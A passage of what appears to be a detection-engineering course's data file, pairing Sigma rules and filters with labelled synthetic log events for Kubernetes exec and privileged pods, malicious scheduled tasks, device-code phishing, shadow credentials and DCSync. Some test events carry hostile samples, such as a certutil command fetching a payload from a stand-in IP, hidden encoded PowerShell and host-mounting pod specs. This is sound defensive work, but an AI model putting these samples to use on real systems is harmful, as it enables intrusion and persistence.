  {"_expect": true, "_note": "An attacker execs into the payments pod over SPDY with an old kubectl", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "subresource": "exec", "namespace": "payments", "name": "payments-api-7d9f"}},
  {"_expect": true, "_note": "The same attacker execs over WebSockets with a current kubectl", "kind": "Event", "verb": "get", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "subresource": "exec", "namespace": "payments", "name": "payments-api-7d9f"}},
  {"_expect": true, "_note": "The attacker creates a privileged pod that shares the node's process namespace", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "namespace": "default", "name": "debug-node"}, "requestObject": {"spec": {"hostPID": true, "containers": [{"name": "shell", "image": "alpine:3.20", "securityContext": {"privileged": true}}]}}},
  {"_expect": true, "_note": "The attacker creates a DaemonSet that mounts each node's root filesystem", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "daemonsets", "namespace": "kube-system", "name": "node-metrics"}, "requestObject": {"spec": {"template": {"spec": {"containers": [{"name": "agent", "image": "alpine:3.20"}], "volumes": [{"name": "root", "hostPath": {"path": "/"}}]}}}}},
  {"_expect": true, "_note": "The attacker runs kubectl debug with the sysadmin profile on a running pod", "kind": "Event", "verb": "patch", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "subresource": "ephemeralcontainers", "namespace": "payments", "name": "payments-api-7d9f"}},
  {"_expect": false, "_note": "A deployment creates an ordinary web pod", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:kube-system:replicaset-controller", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["192.0.2.20"], "objectRef": {"resource": "pods", "namespace": "payments", "name": "payments-api-8a1c"}, "requestObject": {"spec": {"containers": [{"name": "api", "image": "registry.example.com/payments-api:4.2", "securityContext": {"privileged": false}}, {"name": "proxy", "image": "registry.example.com/proxy:1.9"}], "volumes": [{"name": "cache", "emptyDir": {}}]}}},
  {"_expect": false, "_note": "The DaemonSet controller creates the attacker's pod, already caught on the DaemonSet itself", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:kube-system:daemon-set-controller", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["192.0.2.20"], "objectRef": {"resource": "pods", "namespace": "kube-system", "name": "node-metrics-x7k2p"}, "requestObject": {"spec": {"containers": [{"name": "agent", "image": "alpine:3.20"}], "volumes": [{"name": "root", "hostPath": {"path": "/"}}]}}},
  {"_expect": false, "_note": "The Deployment controller creates the ReplicaSet of a privileged Deployment that already alerted", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:kube-system:deployment-controller", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["192.0.2.20"], "objectRef": {"resource": "replicasets", "namespace": "default", "name": "debug-node-6c9d"}, "requestObject": {"spec": {"template": {"spec": {"hostPID": true, "containers": [{"name": "shell", "image": "alpine:3.20", "securityContext": {"privileged": true}}]}}}}},
  {"_expect": false, "_note": "A dashboard lists the pods in payments", "kind": "Event", "verb": "list", "user": {"username": "system:serviceaccount:monitoring:dashboard", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["192.0.2.10"], "objectRef": {"resource": "pods", "namespace": "payments"}}
]
`}],"deeper/scheduled-tasks":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Scheduled task runs from a user folder or script host`,rule:`title: Scheduled task runs from a user folder or script host
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\\AppData\\'
      - '\\Users\\Public\\'
      - '\\Windows\\Temp\\'
      - '\\ProgramData\\'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\\\Users\\\\Public\\\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\Microsoft\\\\Windows\\\\Maintenance\\\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\\\Microsoft\\\\EdgeCore\\\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\\\Program Files (x86)\\\\Google\\\\Update\\\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Scheduled task runs from a user folder or script host`,rule:`title: Scheduled task runs from a user folder or script host
id: 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83
logsource:
  product: windows
  service: security
detection:
  selection_eid:
    EventID: 4698
  selection_paths:
    TaskContent|contains:
      - '\\AppData\\'
      - '\\Users\\Public\\'
      - '\\Windows\\Temp\\'
      - '\\ProgramData\\'
      - '%AppData%'
      - '%LocalAppData%'
      - '%Temp%'
      - '%Public%'
      - '%ProgramData%'
  selection_hosts:
    TaskContent|contains:
      - 'powershell'
      - 'pwsh'
      - 'mshta'
      - 'rundll32'
      - 'regsvr32'
      - 'wscript'
      - 'cscript'
      - 'cmd.exe</Command>'
      - '%ComSpec%'
  condition: selection_eid and (selection_paths or selection_hosts)
level: medium
`,pipelines:[],filters:[`title: OneDrive per-user updater task
logsource:
  product: windows
  service: security
filter:
  rules:
    - 5b2e7c41-8d3a-4f19-a6e2-1c9d4b7f0e83 # Scheduled task runs from a user folder or script host
  selection:
    TaskName|startswith: '\\OneDrive Standalone Update Task-S-1-5-21-'
    TaskContent|contains: '<Command>%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe</Command>'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "schtasks creates a logon task that runs a payload from the Public folder", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\ContosoSync", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>C:\\\\Users\\\\Public\\\\svc.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A loader registers a task that runs hidden, encoded PowerShell", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\Microsoft\\\\Windows\\\\Maintenance\\\\Cleanup", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -nop -enc SQBFAFgA</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "Register-ScheduledTask stores the AppData path as an unexpanded variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\EdgeUpdateCore", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%LocalAppData%\\\\Microsoft\\\\EdgeCore\\\\msedgeupd.exe</Command></Exec></Actions></Task>"},
  {"_expect": true, "_note": "A COM-created task starts cmd through the ComSpec variable", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\Updater", "TaskContent": "<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>%ComSpec%</Command><Arguments>/c certutil -urlcache -f http://203.0.113.7/p.txt %Temp%\\\\p.exe</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "Google Update registers its machine-wide updater from Program Files", "EventID": 4698, "SubjectUserName": "SYSTEM", "TaskName": "\\\\GoogleUpdateTaskMachineUA", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>C:\\\\Program Files (x86)\\\\Google\\\\Update\\\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec></Actions></Task>"},
  {"_expect": false, "_note": "OneDrive registers its per-user updater task", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><TimeTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\\\Microsoft\\\\OneDrive\\\\OneDriveStandaloneUpdater.exe</Command><Arguments>/reporting</Arguments></Exec></Actions></Task>"},
  {"_expect": true, "_note": "An operator names their task after the OneDrive updater", "EventID": 4698, "SubjectUserName": "alice", "TaskName": "\\\\OneDrive Standalone Update Task-S-1-5-21-1004336348-1177238915-682003330-1104", "TaskContent": "<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>%localappdata%\\\\Temp\\\\odu.exe</Command></Exec></Actions></Task>"}
]
`}],"deeper/device-code-phishing":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Device code sign-in`,rule:`title: Device code sign-in
logsource:
  product: azure
  service: signinlogs
detection:
  selection:
    properties.message: Device Code
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "The target types the attacker's code at microsoft.com/devicelogin and completes MFA", "UserPrincipalName": "amira.haddad@contoso.com", "AppId": "29d9ed98-a469-4536-ade2-f981bc1d605e", "AppDisplayName": "Microsoft Authentication Broker", "ResourceDisplayName": "Microsoft Graph", "AuthenticationProtocol": "deviceCode", "ResultType": "0", "IPAddress": "203.0.113.44", "IsInteractive": true},
  {"_expect": true, "_note": "A Teams Rooms device in the Sydney office signs in with a device code", "UserPrincipalName": "mtr-syd-level3@contoso.com", "AppDisplayName": "Microsoft Teams", "ResourceDisplayName": "Microsoft Teams Services", "AuthenticationProtocol": "deviceCode", "ResultType": "0", "IPAddress": "198.51.100.20", "IsInteractive": true},
  {"_expect": false, "_note": "A user signs in to Outlook on the web with the authorization code flow", "UserPrincipalName": "amira.haddad@contoso.com", "AppDisplayName": "Office 365 Exchange Online", "ResourceDisplayName": "Office 365 Exchange Online", "AuthenticationProtocol": "oAuth2", "ResultType": "0", "IPAddress": "198.51.100.31", "IsInteractive": true},
  {"_expect": false, "_note": "The target enters an expired code and the sign-in fails", "UserPrincipalName": "liam.oconnor@contoso.com", "AppDisplayName": "Microsoft Office", "ResourceDisplayName": "Microsoft Graph", "AuthenticationProtocol": "deviceCode", "ResultType": "70019", "IPAddress": "203.0.113.44", "IsInteractive": true}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Device code sign-in to Entra ID`,rule:`title: Device code sign-in to Entra ID
id: 0d7c4e1a-6b52-4f3e-9a8d-2c51e7f0b934
logsource:
  product: azure
  service: signinlogs
detection:
  selection:
    AuthenticationProtocol: deviceCode
    ResultType: '0'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Meeting room devices allowed to use device code
logsource:
  product: azure
  service: signinlogs
filter:
  rules:
    - 0d7c4e1a-6b52-4f3e-9a8d-2c51e7f0b934 # Device code sign-in to Entra ID
  meeting_rooms:
    UserPrincipalName|startswith: 'mtr-'
    IPAddress|cidr: 198.51.100.0/24
  condition: not meeting_rooms
`],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "The target types the attacker's code at microsoft.com/devicelogin and completes MFA", "UserPrincipalName": "amira.haddad@contoso.com", "AppId": "29d9ed98-a469-4536-ade2-f981bc1d605e", "AppDisplayName": "Microsoft Authentication Broker", "ResourceDisplayName": "Microsoft Graph", "AuthenticationProtocol": "deviceCode", "ResultType": "0", "IPAddress": "203.0.113.44", "IsInteractive": true},
  {"_expect": false, "_note": "A Teams Rooms device in the Sydney office signs in with a device code", "UserPrincipalName": "mtr-syd-level3@contoso.com", "AppDisplayName": "Microsoft Teams", "ResourceDisplayName": "Microsoft Teams Services", "AuthenticationProtocol": "deviceCode", "ResultType": "0", "IPAddress": "198.51.100.20", "IsInteractive": true},
  {"_expect": true, "_note": "An attacker signs in with a phished meeting room account from a hosting provider", "UserPrincipalName": "mtr-syd-level3@contoso.com", "AppDisplayName": "Microsoft Office", "ResourceDisplayName": "Microsoft Graph", "AuthenticationProtocol": "deviceCode", "ResultType": "0", "IPAddress": "192.0.2.77", "IsInteractive": true},
  {"_expect": false, "_note": "A user signs in to Outlook on the web with the authorization code flow", "UserPrincipalName": "amira.haddad@contoso.com", "AppDisplayName": "Office 365 Exchange Online", "ResourceDisplayName": "Office 365 Exchange Online", "AuthenticationProtocol": "oAuth2", "ResultType": "0", "IPAddress": "198.51.100.31", "IsInteractive": true},
  {"_expect": false, "_note": "The target enters an expired code and the sign-in fails", "UserPrincipalName": "liam.oconnor@contoso.com", "AppDisplayName": "Microsoft Office", "ResourceDisplayName": "Microsoft Graph", "AuthenticationProtocol": "deviceCode", "ResultType": "70019", "IPAddress": "203.0.113.44", "IsInteractive": true}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`device-registration-through-the-broker`,text:`Device registration through the broker`},title:`Device code token used to register a device`,rule:`title: Device code token used to register a device
logsource:
  product: azure
  service: signinlogs
detection:
  selection_flow:
    - AuthenticationProtocol: deviceCode
    - OriginalTransferMethod: deviceCodeFlow
  selection_broker:
    AppId: 29d9ed98-a469-4536-ade2-f981bc1d605e
    ResourceDisplayName: Device Registration Service
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "The attacker swaps the broker refresh token for a device registration token", "UserPrincipalName": "amira.haddad@contoso.com", "AppId": "29d9ed98-a469-4536-ade2-f981bc1d605e", "ResourceDisplayName": "Device Registration Service", "AuthenticationProtocol": "none", "OriginalTransferMethod": "deviceCodeFlow", "ResultType": "0", "IPAddress": "203.0.113.44", "IsInteractive": false},
  {"_expect": false, "_note": "A new laptop joins Entra ID during Autopilot setup", "UserPrincipalName": "liam.oconnor@contoso.com", "AppId": "29d9ed98-a469-4536-ade2-f981bc1d605e", "ResourceDisplayName": "Device Registration Service", "AuthenticationProtocol": "oAuth2", "OriginalTransferMethod": "none", "ResultType": "0", "IPAddress": "198.51.100.31", "IsInteractive": true}
]
`}],"deeper/shadow-credentials":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Shadow credentials added (tuned too far)`,rule:`title: Shadow credentials added (tuned too far)
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5136
    AttributeLDAPDisplayName: 'msDS-KeyCredentialLink'
    AttributeValue|startswith: 'B:828:'
  filter_sync:
    SubjectUserName|startswith: 'MSOL_'
  filter_machine:
    SubjectUserName|endswith: '$'
  condition: selection and not 1 of filter_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Whisker run by the help desk account adds a key to adm_jdoe", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:0002000020000101A7C3E5...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{6a1c2b0e-4f8d-4c1a-9e7b-2d5f3a8c9e01}"},
  {"_expect": true, "_note": "pyWhisker writes a key blob of a different length to srv-sql01", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:826:0002000020000101F04D9B...:CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{0b7e4d21-93a6-4f2e-8c15-7a9d0e6b3f42}"},
  {"_expect": true, "_note": "An NTLM relay of WS042$ to LDAP writes a key to its own object", "EventID": 5136, "SubjectUserName": "WS042$", "ObjectDN": "CN=WS042,OU=Workstations,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:00020000200001013B8E21...:CN=WS042,OU=Workstations,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{c3e9a7f0-12b4-4d6e-a8f1-5e0b9c2d7a63}"},
  {"_expect": false, "_note": "Entra Connect writes a Windows Hello for Business key back to jdoe", "EventID": 5136, "SubjectUserName": "MSOL_1a2b3c4d5e6f", "ObjectDN": "CN=jdoe,OU=Staff,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:000200002000010188D14A...:CN=jdoe,OU=Staff,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{8f2d6c3a-7b1e-4a90-b4c2-1e7f5d9a0b84}"},
  {"_expect": true, "_note": "An attacker writes a key through an account they named MSOL_backup", "EventID": 5136, "SubjectUserName": "MSOL_backup", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:00020000200001019D0F6E...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{2e5a8b1d-6c4f-4e3a-9d07-b8c1f2a6e5d9}"},
  {"_expect": false, "_note": "Certipy's cleanup deletes the key it added a few seconds earlier", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:0002000020000101A7C3E5...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14675", "OpCorrelationID": "{5d1f9e2c-0a7b-4c8d-b6e3-9f4a2c1d8e70}"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Key credential added to an AD object`,rule:`title: Key credential added to an AD object
id: bac40936-e4d9-474c-94b7-21c17ff384b0
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5136
    AttributeLDAPDisplayName: 'msDS-KeyCredentialLink'
    OperationType: '%%14674'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Expected key credential writers
logsource:
  product: windows
  service: security
filter:
  rules:
    - bac40936-e4d9-474c-94b7-21c17ff384b0 # Key credential added to an AD object
  entra_connect:
    SubjectUserName: MSOL_1a2b3c4d5e6f
  device_objects:
    ObjectClass: msDS-Device
  condition: not (entra_connect or device_objects)
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Whisker run by the help desk account adds a key to adm_jdoe", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:0002000020000101A7C3E5...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{6a1c2b0e-4f8d-4c1a-9e7b-2d5f3a8c9e01}"},
  {"_expect": true, "_note": "pyWhisker writes a key blob of a different length to srv-sql01", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:826:0002000020000101F04D9B...:CN=SRV-SQL01,OU=Servers,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{0b7e4d21-93a6-4f2e-8c15-7a9d0e6b3f42}"},
  {"_expect": true, "_note": "An NTLM relay of WS042$ to LDAP writes a key to its own object", "EventID": 5136, "SubjectUserName": "WS042$", "ObjectDN": "CN=WS042,OU=Workstations,DC=contoso,DC=com", "ObjectClass": "computer", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:00020000200001013B8E21...:CN=WS042,OU=Workstations,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{c3e9a7f0-12b4-4d6e-a8f1-5e0b9c2d7a63}"},
  {"_expect": false, "_note": "Entra Connect writes a Windows Hello for Business key back to jdoe", "EventID": 5136, "SubjectUserName": "MSOL_1a2b3c4d5e6f", "ObjectDN": "CN=jdoe,OU=Staff,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:000200002000010188D14A...:CN=jdoe,OU=Staff,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{8f2d6c3a-7b1e-4a90-b4c2-1e7f5d9a0b84}"},
  {"_expect": true, "_note": "An attacker writes a key through an account they named MSOL_backup", "EventID": 5136, "SubjectUserName": "MSOL_backup", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:00020000200001019D0F6E...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{2e5a8b1d-6c4f-4e3a-9d07-b8c1f2a6e5d9}"},
  {"_expect": false, "_note": "Certipy's cleanup deletes the key it added a few seconds earlier", "EventID": 5136, "SubjectUserName": "hd_mlee", "ObjectDN": "CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "ObjectClass": "user", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:0002000020000101A7C3E5...:CN=adm_jdoe,OU=Admins,DC=contoso,DC=com", "OperationType": "%%14675", "OpCorrelationID": "{5d1f9e2c-0a7b-4c8d-b6e3-9f4a2c1d8e70}"},
  {"_expect": false, "_note": "Device registration writes a key to a registered device object", "EventID": 5136, "SubjectUserName": "svc_adfs", "ObjectDN": "CN=8e2b4f1a-6d3c-4b7e-9a05-c1f8d2e6b930,CN=RegisteredDevices,DC=contoso,DC=com", "ObjectClass": "msDS-Device", "AttributeLDAPDisplayName": "msDS-KeyCredentialLink", "AttributeValue": "B:828:0002000020000101C6A07B...:CN=8e2b4f1a-6d3c-4b7e-9a05-c1f8d2e6b930,CN=RegisteredDevices,DC=contoso,DC=com", "OperationType": "%%14674", "OpCorrelationID": "{9a3e7c5b-2f1d-4e8a-b0c6-4d9f1e2a7b35}"}
]
`}],"deeper/dcsync":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`event-4662-during-dcsync`,text:`Event 4662 during DCSync`},title:`DCSync by a non-machine account`,rule:`title: DCSync by a non-machine account
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4662
    Properties|contains:
      - '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'
      - '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'
      - '89e95b76-444d-4c62-991a-0facbeda640c'
  filter_machine:
    SubjectUserName|endswith: '$'
  condition: selection and not filter_machine
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker logged on as adm_jdoe replicates password data from DC01", "EventID": 4662, "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": false, "_note": "Domain controller DC02 replicates changes from DC01", "EventID": 4662, "SubjectUserName": "DC02$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": true, "_note": "An attacker uses the computer account of a backup server that was granted replication rights", "EventID": 4662, "SubjectUserName": "BKP01$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": false, "_note": "An administrator reads the properties of a user object", "EventID": 4662, "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "ObjectType": "%{bf967aba-0de6-11d0-a285-00aa003049e2}", "AccessMask": "0x10", "Properties": "%%7684 {77b5b886-944a-11d1-aebd-0000f80367c1} {bf967aba-0de6-11d0-a285-00aa003049e2}"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`allow-named-accounts`,text:`Allow named accounts`},title:`DCSync by an account that is not a domain controller`,rule:`title: DCSync by an account that is not a domain controller
id: 5071c509-e10d-49e5-926d-74aae4453bc7
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4662
    Properties|contains:
      - '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'
      - '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'
      - '89e95b76-444d-4c62-991a-0facbeda640c'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Accounts allowed to replicate
logsource:
  product: windows
  service: security
filter:
  rules:
    - 5071c509-e10d-49e5-926d-74aae4453bc7 # DCSync by an account that is not a domain controller
  domain_controllers:
    SubjectUserName:
      - DC01$
      - DC02$
  entra_connect:
    SubjectUserName: MSOL_1a2b3c4d5e6f
  condition: not (domain_controllers or entra_connect)
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker logged on as adm_jdoe replicates password data from DC01", "EventID": 4662, "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": false, "_note": "Domain controller DC02 replicates changes from DC01", "EventID": 4662, "SubjectUserName": "DC02$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": true, "_note": "An attacker uses the computer account of a backup server that was granted replication rights", "EventID": 4662, "SubjectUserName": "BKP01$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
  {"_expect": false, "_note": "The Entra Connect sync account replicates password hashes on its schedule", "EventID": 4662, "SubjectUserName": "MSOL_1a2b3c4d5e6f", "SubjectDomainName": "CONTOSO", "ObjectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", "AccessMask": "0x100", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"},
